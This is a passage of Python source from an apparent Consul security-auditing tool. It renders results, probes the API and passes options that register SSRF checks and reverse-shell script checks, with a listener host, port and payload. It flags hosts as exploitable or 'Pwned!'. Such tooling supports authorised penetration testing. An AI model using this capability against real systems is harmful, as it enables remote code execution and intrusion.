        checks_source = str(record.get("checks_list_source") or "").strip()
        check_dump_id = str(record.get("check_dump_id") or "").strip()
        source_suffix = f" (source:{checks_source})" if debug and checks_source else ""
        filter_suffix = f" (id:{check_dump_id})" if check_dump_id else ""
        if isinstance(checks_items, list):
            lines.append(f"{prefix} [*] Agent Checks{filter_suffix}{source_suffix} (count:{len(checks_items)})")
            if not checks_items:
                lines.append(f"{prefix} <check not found>" if check_dump_id else f"{prefix} <no checks>")
            for item in checks_items:
                if not isinstance(item, dict):
                    continue
                check_id = str(item.get("check_id") or "").strip()
                if not check_id:
                    continue
                check_name = str(item.get("name") or "").strip()
                status_text = str(item.get("status") or "-")
                service_id = str(item.get("service_id") or "").strip()
                if not dump_requested:
                    summary = f"{check_id} (status:{status_text})"
                    if service_id:
                        summary += f" (service:{service_id})"
                    if check_name and check_name != "-":
                        summary += f" (name:{_normalize_inline_text(check_name)})"
                    lines.append(f"{prefix} {summary}")
                    continue

                header = f"{prefix} [*] Check (id:{check_id}) (status:{status_text})"
                if service_id:
                    header += f" (service:{service_id})"
                if check_name and check_name != "-":
                    header += f" (name:{_normalize_inline_text(check_name)})"
                lines.append(header)

                for field in ("script", "type", "namespace", "partition", "http", "tcp", "grpc", "method"):
                    value = str(item.get(field) or "").strip()
                    if value:
                        lines.append(f"{prefix} {field}={value}")

                args = item.get("args")
                if isinstance(args, list) and args:
                    for idx, arg in enumerate(args):
                        lines.append(f"{prefix} arg[{idx}]={str(arg)}")

                for field in ("interval", "timeout", "ttl", "deregister_after"):
                    value = str(item.get(field) or "").strip()
                    if value:
                        lines.append(f"{prefix} {field}={value}")

                notes = str(item.get("notes") or "").strip()
                if notes:
                    lines.append(f"{prefix} notes={_normalize_inline_text(notes)}")
                definition_raw = str(item.get("definition_raw") or "").strip()
                if definition_raw:
                    lines.append(f"{prefix} definition={definition_raw}")
                output = str(item.get("output") or "").strip()
                if output:
                    lines.append(f"{prefix} output={_normalize_inline_text(output)}")
        elif checks_error:
            lines.append(f"{prefix} [*] Agent Checks{filter_suffix}{source_suffix}")
            lines.append(f"{prefix} [-] checks unavailable err={_clip(checks_error, 120)}")
        else:
            lines.append(f"{prefix} [*] Agent Checks{filter_suffix}{source_suffix}")
            lines.append(f"{prefix} [-] checks unavailable")

    if bool(record.get("nodes_list_requested")):
        nodes_items = record.get("nodes_list")
        nodes_error = str(record.get("nodes_list_error") or "").strip()
        nodes_source = str(record.get("nodes_list_source") or "").strip()
        node_dump_name = str(record.get("node_dump_name") or "").strip()
        source_suffix = f" (source:{nodes_source})" if debug and nodes_source else ""
        filter_suffix = f" (node:{node_dump_name})" if node_dump_name else ""
        lines.append(f"{prefix} [*] Nodes{filter_suffix}{source_suffix}")
        if isinstance(nodes_items, list):
            if not nodes_items:
                lines.append(f"{prefix} <node not found>" if node_dump_name else f"{prefix} <no nodes>")
            for item in nodes_items:
                if not isinstance(item, dict):
                    continue
                name = str(item.get("name") or "").strip()
                if not name:
                    continue
                if dump_requested:
                    addr = str(item.get("address") or "-")
                    dc = str(item.get("datacenter") or "-")
                    lines.append(f"{prefix} {name} (addr:{addr}) (dc:{dc})")
                else:
                    lines.append(f"{prefix} {name}")
        elif nodes_error:
            lines.append(f"{prefix} [-] nodes unavailable err={_clip(nodes_error, 120)}")
        else:
            lines.append(f"{prefix} [-] nodes unavailable")

    service_result = record.get("service_result")
    if isinstance(service_result, dict) and str(service_result.get("name") or "").strip():
        service_name = str(service_result.get("name") or "").strip()
        action = str(service_result.get("action") or "create").strip().lower()
        service_args = str(service_result.get("args") or "").strip()
        lines.append(f"{prefix} [*] Service {service_name}")
        if bool(service_result.get("ok")):
            verb = "deleted" if action == "delete" else "created"
            lines.append(f"{prefix} [+] service {verb}")
            if action != "delete" and service_args:
                lines.append(f"{prefix} args={_normalize_inline_text(service_args)}")
        else:
            verb = "delete" if action == "delete" else "create"
            err = _clip(str(service_result.get("error") or "service action failed"), 120)
            status_code = service_result.get("status")
            if debug and isinstance(status_code, int) and status_code > 0:
                lines.append(f"{prefix} [-] service {verb} failed err={err} status={status_code}")
            else:
                lines.append(f"{prefix} [-] service {verb} failed err={err}")

    ssrf_results = record.get("ssrf_results")
    if isinstance(ssrf_results, list) and ssrf_results:
        lines.append(f"{prefix} [*] SSRF Check")
        total = len(ssrf_results)
        for index, item in enumerate(ssrf_results, start=1):
            if not isinstance(item, dict):
                continue
            target_url = str(item.get("target_url") or "-")
            lines.append(f"{prefix} [*] SSRF {index}/{total} -> {target_url}")
            if bool(item.get("registered")):
                lines.append(f"{prefix} [+] check registered")
            else:
                err = _clip(str(item.get("register_error") or "register failed"), 120)
                lines.append(f"{prefix} [-] check register failed err={err}")
            status_text = str(item.get("status") or "").strip()
            output_text = str(item.get("output") or "").strip()
            poll_error = str(item.get("poll_error") or "").strip()
            if status_text == "passing":
                lines.append(f"{prefix} [+] probe status={status_text}")
            elif status_text:
                lines.append(f"{prefix} [-] probe status={status_text}")
            elif poll_error:
                lines.append(f"{prefix} [-] probe failed err={_clip(poll_error, 120)}")
            if output_text:
                lines.append(f"{prefix} output={' '.join(output_text.split())}")
            if bool(item.get("deregistered")):
                lines.append(f"{prefix} [+] check deregistered")
            else:
                dereg_err = _clip(str(item.get("deregister_error") or "deregister failed"), 120)
                lines.append(f"{prefix} [-] check deregister failed err={dereg_err}")

    script_revshell = record.get("script_revshell")
    if isinstance(script_revshell, dict):
        if str(script_revshell.get("action") or "").strip().lower() == "delete":
            target_check_id = str(script_revshell.get("target_check_id") or "").strip()
            if target_check_id:
                lines.append(f"{prefix} [*] Reverse-shell cleanup (check_id:{target_check_id})")
            else:
                prefix_text = str(script_revshell.get("check_id_prefix") or _CONSUL_REVSHELL_CHECK_ID_PREFIX)
                lines.append(f"{prefix} [*] Reverse-shell cleanup (prefix:{prefix_text})")
            if not bool(script_revshell.get("queried")):
                err = str(script_revshell.get("query_error") or "checks query failed").strip()
                lines.append(f"{prefix} [-] checks query failed err={_clip(err, 120)}")
            else:
                matched = int(script_revshell.get("matched") or 0)
                deleted = int(script_revshell.get("deleted") or 0)
                lines.append(f"{prefix} [*] matched={matched} deleted={deleted}")
                items = script_revshell.get("items")
                if isinstance(items, list):
                    if not items:
                        lines.append(
                            f"{prefix} <check not found>" if target_check_id else f"{prefix} <no revshell checks>"
                        )
                    for item in items:
                        if not isinstance(item, dict):
                            continue
                        check_id = str(item.get("check_id") or "-")
                        if bool(item.get("ok")):
                            lines.append(f"{prefix} [+] check deregistered id={check_id}")
                        else:
                            err = str(item.get("error") or "").strip()
                            status_code = item.get("status")
                            if not err and status_code is not None:
                                err = f"status={status_code}"
                            lines.append(
                                f"{prefix} [-] check deregister failed id={check_id} err={_clip(err or 'unknown', 120)}"
                            )
        else:
            listener = str(script_revshell.get("listener") or "-")
            auto_cleanup = bool(script_revshell.get("auto_cleanup", True))
            lines.append(
                f"{prefix} [*] Reverse-shell script-check (listener:{listener}) "
                f"(auto_cleanup:{_bool_text(auto_cleanup)})"
            )
            payload_text = str(script_revshell.get("script") or "").strip()
            if payload_text:
                lines.append(f"{prefix} [*] payload={_normalize_inline_text(payload_text)}")
            if script_revshell.get("registered"):
                check_id = str(script_revshell.get("check_id") or "-")
                wait_seconds = script_revshell.get("wait_seconds")
                if isinstance(wait_seconds, (int, float)):
                    wait_text = f"{wait_seconds:.1f}s"
                else:
                    wait_text = "-"
                lines.append(f"{prefix} [+] check registered id={check_id} wait={wait_text}")
                if auto_cleanup:
                    if script_revshell.get("deregistered"):
                        lines.append(f"{prefix} [+] check deregistered")
                    else:
                        dereg_err_value = script_revshell.get("deregister_error")
                        dereg_status = script_revshell.get("deregister_status")
                        if not dereg_err_value and dereg_status is not None:
                            dereg_err_value = f"status={dereg_status}"
                        lines.append(
                            f"{prefix} [-] check deregister failed err={_clip(str(dereg_err_value or 'unknown'), 120)}"
                        )
                else:
                    lines.append(f"{prefix} [*] check left registered (use --delete --check-id {check_id})")
            else:
                register_err = script_revshell.get("register_error")
                register_status = script_revshell.get("register_status")
                if not register_err and register_status is not None:
                    register_err = f"status={register_status}"
                lines.append(f"{prefix} [-] check register failed err={_clip(str(register_err or 'unknown'), 120)}")

    return lines


def _render_colored_consul_line(console: Console, line: str) -> bool:
    if render_colored_marker_line(
        console,
        line,
        tag=_CONSUL_TAG,
        include_auth_required=False,
        booleans=(
            BooleanColorRule(
                "auth required", true_color="bright_green", false_color="true_red", unknown_color="orange"
            ),
            *(BooleanColorRule(name, unknown_color="orange") for name in _CONSUL_SCOPE_NAMES),
        ),
        literals=(
            ("(rce:True)", "true_red"),
            ("(rce:False)", "bright_green"),
            ("(rce:unknown)", "orange"),
            ("(Token not found)", "bright_green"),
            ("(EnableLocalScriptChecks:True)", "true_red"),
            ("(EnableRemoteScriptChecks:True)", "true_red"),
            ("(local_script_checks:True)", "true_red"),
            ("(remote_script_checks:True)", "true_red"),
            ("Pwned!", "orange"),
        ),
        counts=(
            CountColorRule("kv", "true_red", unknown_color="orange", zero_color="bright_green"),
            CountColorRule("services", "true_red", unknown_color="orange", zero_color="bright_green"),
            CountColorRule("agent", "true_red", unknown_color="orange", zero_color="bright_green"),
            CountColorRule("agents", "true_red", unknown_color="orange", zero_color="bright_green"),
            CountColorRule("count", "true_red", unknown_color="orange", zero_color="bright_green"),
        ),
        extra_spans=lambda marker, payload: (
            [(payload.index(" unverified") + 1, len(payload), "orange")]
            if marker == "[*]" and " unverified" in payload
            else []
        ),
    ):
        return True
    if line.startswith(_CONSUL_TAG) and "\t" in line:
        return render_tagged_detail_line(console, line, tag=_CONSUL_TAG, default_color="orange")
    return False


def _consul_lifecycle_call(ctx: Any, options: dict[str, Any], *, run_deep_checks: bool) -> dict[str, Any]:
    state = ctx.lifecycle_state
    if not isinstance(state, ConsulLifecycleState) or state.scheme is None:
        raise TypeError("consul lifecycle state is unavailable")
    credential = ctx.credential
    with _ConsulLifecycleReplay(state):
        result = _call_audit_consul_host_with_thread_debug(
            str(ctx.host),
            int(ctx.port),
            float(getattr(ctx.args, "timeout", 5.0)),
            int(getattr(ctx.args, "retries", 0) or 0),
            token=credential.token,
            username=credential.username,
            password=credential.password,
            do_ssrf=bool(options["do_ssrf"]),
            ssrf_urls=list(options["ssrf_urls"]),
            show_keys=bool(options["show_keys"]),
            kv_key=options["kv_key"],
            dump_requested=bool(options["dump_requested"]),
            dump_all_requested=bool(options["dump_all_requested"]),
            show_services=bool(options["show_services"]),
            show_agents=bool(options["show_agents"]),
            show_checks=bool(options["show_checks"]),
            check_dump_id=options["check_dump_id"],
            show_nodes=bool(options["show_nodes"]),
            service_name=options["service_name"],
            service_dump_name=options["service_dump_name"],
            agent_dump_name=options["agent_dump_name"],
            node_dump_name=options["node_dump_name"],
            delete_service=bool(options["delete_service"]),
            service_args=options["service_args"],
            revshell_enabled=bool(options["revshell_enabled"]),
            delete_revshell=bool(options["delete_revshell"]),
            revshell_listen=bool(options["revshell_listen"]),
            revshell_host=options["revshell_host"],
            revshell_port=options["revshell_port"],
            revshell_payload=options["revshell_payload"],
            revshell_check_id=options["revshell_check_id"],
            preferred_scheme=state.scheme,
            debug=bool(getattr(ctx.args, "debug", False)),
            run_deep_checks=run_deep_checks,
            debug_emit=ctx.debug_emit,
            dump_limit=options["dump_limit"],
        )
    result["tls_client_cert_used"] = bool(state.scheme == "https" and state.client_cert and state.client_key)
    supplied_token = getattr(getattr(ctx, "credential", None), "token", None)
    if supplied_token is not None:
        # Input provenance, not a successful authentication claim. The attempt
        # ledger needs it to distinguish two token candidates with no user/pass.
        result["token"] = supplied_token
        result.setdefault(
            "credential_state",
            "valid"
            if result.get("auth_valid") is True
            else "invalid"
            if result.get("auth_valid") is False
            else "unverified",
        )
    return result


def detect_consul(ctx: Any, options: dict[str, Any]) -> dict[str, Any]:
    return run_sync(_detect_consul_steps(ctx, options))


def _detect_consul_steps(ctx: Any, options: dict[str, Any]) -> Any:
    state = ctx.lifecycle_state
    if not isinstance(state, ConsulLifecycleState):
        raise TypeError("consul lifecycle state is unavailable")
    attempts = max(1, int(getattr(ctx.args, "retries", 0) or 0) + 1)
    target_preferred = str(ctx.target.scheme) if ctx.target is not None and ctx.target.scheme else None
    preferred = state.preferred_scheme or target_preferred
    for attempt in range(attempts):
        with _ConsulLifecycleReplay(state):
            detected, scheme, insecure, tls_auto, leader, error = yield DetectCall(
                _probe_consul_scheme,
                (str(ctx.host), int(ctx.port), float(getattr(ctx.args, "timeout", 5.0))),
                {"preferred_scheme": preferred, "allow_scheme_fallback": not state.strict_scheme},
            )
        if detected and scheme is not None:
            state.scheme = scheme
            state.insecure = insecure
            state.tls_auto_insecure = tls_auto
            state.leader = leader
            with _ConsulLifecycleReplay(state):
                state.anonymous_scopes = yield DetectCall(
                    _consul_access_matrix,
                    (str(ctx.host), int(ctx.port), float(getattr(ctx.args, "timeout", 5.0))),
                    {"scheme": scheme, "insecure": insecure, "headers": None},
                )
                state.anonymous_self = yield DetectCall(
                    _agent_self_probe,
                    (str(ctx.host), int(ctx.port), float(getattr(ctx.args, "timeout", 5.0))),
                    {"scheme": scheme, "insecure": insecure, "headers": None},
                )
            anonymous_ctx = type("_AnonymousConsulContext", (), {})()
            anonymous_ctx.args = ctx.args
            anonymous_ctx.host = ctx.host
            anonymous_ctx.port = ctx.port
            anonymous_ctx.target = ctx.target
            anonymous_ctx.lifecycle_state = state
            anonymous_ctx.debug_emit = ctx.debug_emit
            anonymous_ctx.credential = type(
                "_AnonymousCredential",
                (),
                {"username": None, "password": None, "token": None, "source": "anonymous"},
            )()
            payload = yield DetectCall(_consul_lifecycle_call, (anonymous_ctx, options), {"run_deep_checks": False})
            # Both sync and native async detection use this continuation.
            # Enabled configuration permits a probe, but completion is unknown.
            if payload.get("rce") is True:
                payload["rce"] = None
            return payload
        if error is None or attempt >= attempts - 1:
            return {
                "timestamp": utc_now_iso(),
                "host": str(ctx.host),
                "port": int(ctx.port),
                "is_consul": False,
                "status": "fail" if error else "not_consul",
                "error": error or "not a Consul API",
            }
        (yield DetectDelay(_retry_delay(attempt)))
    raise AssertionError("unreachable")


def authenticate_consul(ctx: Any, _detect_record: Any, options: dict[str, Any]) -> dict[str, Any]:
    state = ctx.lifecycle_state
    if not isinstance(state, ConsulLifecycleState) or state.scheme is None:
        raise TypeError("consul lifecycle state is unavailable")
    credential = ctx.credential
    if credential.token is None and credential.username is None and credential.password is None:
        return _consul_lifecycle_call(ctx, options, run_deep_checks=False)
    headers = _consul_headers(credential.token, credential.username, credential.password)
    _prepare_auth_cache(state, headers)
    state.auth_identity = None
    with _ConsulLifecycleReplay(state):
        state.auth_scopes = _consul_access_matrix(
            str(ctx.host),
            int(ctx.port),
            float(getattr(ctx.args, "timeout", 5.0)),
            scheme=state.scheme,
            insecure=state.insecure,
            headers=headers,
        )
        state.auth_self = _agent_self_probe(
            str(ctx.host),
            int(ctx.port),
            float(getattr(ctx.args, "timeout", 5.0)),
            scheme=state.scheme,
            insecure=state.insecure,
            headers=headers,
        )
        if credential.token is not None:
            state.auth_identity = _acl_token_self_probe(
                str(ctx.host),
                int(ctx.port),
                float(getattr(ctx.args, "timeout", 5.0)),
                scheme=state.scheme,
                insecure=state.insecure,
                headers=headers,
            )
    return _consul_lifecycle_call(ctx, options, run_deep_checks=False)


def collect_consul_data(ctx: Any, _record: Any, options: dict[str, Any]) -> dict[str, Any]:
    state = ctx.lifecycle_state
    if not isinstance(state, ConsulLifecycleState):
        raise TypeError("consul lifecycle state is unavailable")
    if state.deep_record is None:
        if bool(getattr(ctx.args, "discover", False)) and bool(options.get("dump_requested")):
            source = _record.to_dict() if hasattr(_record, "to_dict") else dict(_record or {})
            state.discovery_collector = DiscoveryCollector("consul", ctx, source)
            state.discovery_collector.declare_sources("kv_catalog", "kv_values", "agent_services", "agent_checks")
        state.deep_record = _consul_lifecycle_call(ctx, options, run_deep_checks=True)
        if state.discovery_collector is not None:
            from .discover import discover_agent_definitions, discover_config_entries

            key = options.get("kv_key")
            if key is None:
                key = getattr(ctx.args, "kv_key", None)
            selector = next(
                (
                    name
                    for name in (
                        "service_dump_name",
                        "agent_dump_name",
                        "node_dump_name",
                        "check_dump_id",
                        "agent_name",
                        "node_name",
                    )
                    if options.get(name) or getattr(ctx.args, name, None)
                ),
                None,
            )
            headers = _consul_headers(ctx.credential.token, ctx.credential.username, ctx.credential.password)
            try:
                config_outcome = discover_config_entries(
                    ctx,
                    state,
                    state.discovery_collector,
                    headers=headers,
                    key=key,
                    object_selector=selector,
                )
                if config_outcome is not False:
                    discover_agent_definitions(
                        ctx,
                        state,
                        state.discovery_collector,
                        headers=headers,
                        key=key,
                        object_selector=selector,
                    )
            finally:
                state.deep_record["content_discovery"] = state.discovery_collector.result()
    return state.deep_record


# Typed runner boundary -----------------------------------------------------
host_stage = _call_audit_consul_host_with_thread_debug


_ASYNC_DETECT_STEPS: dict[Any, Any] = {
    _agent_self_probe: _agent_self_probe_steps,
    _consul_access_matrix: _consul_access_matrix_steps,
    _consul_get_json_any: _consul_get_json_any_steps,
    _http_request: _http_request_steps,
    _probe_consul_scheme: _probe_consul_scheme_steps,
    _request_with_tls_fallback: _request_with_tls_fallback_steps,
    _scope_probe: _scope_probe_steps,
    detect_consul: _detect_consul_steps,
}
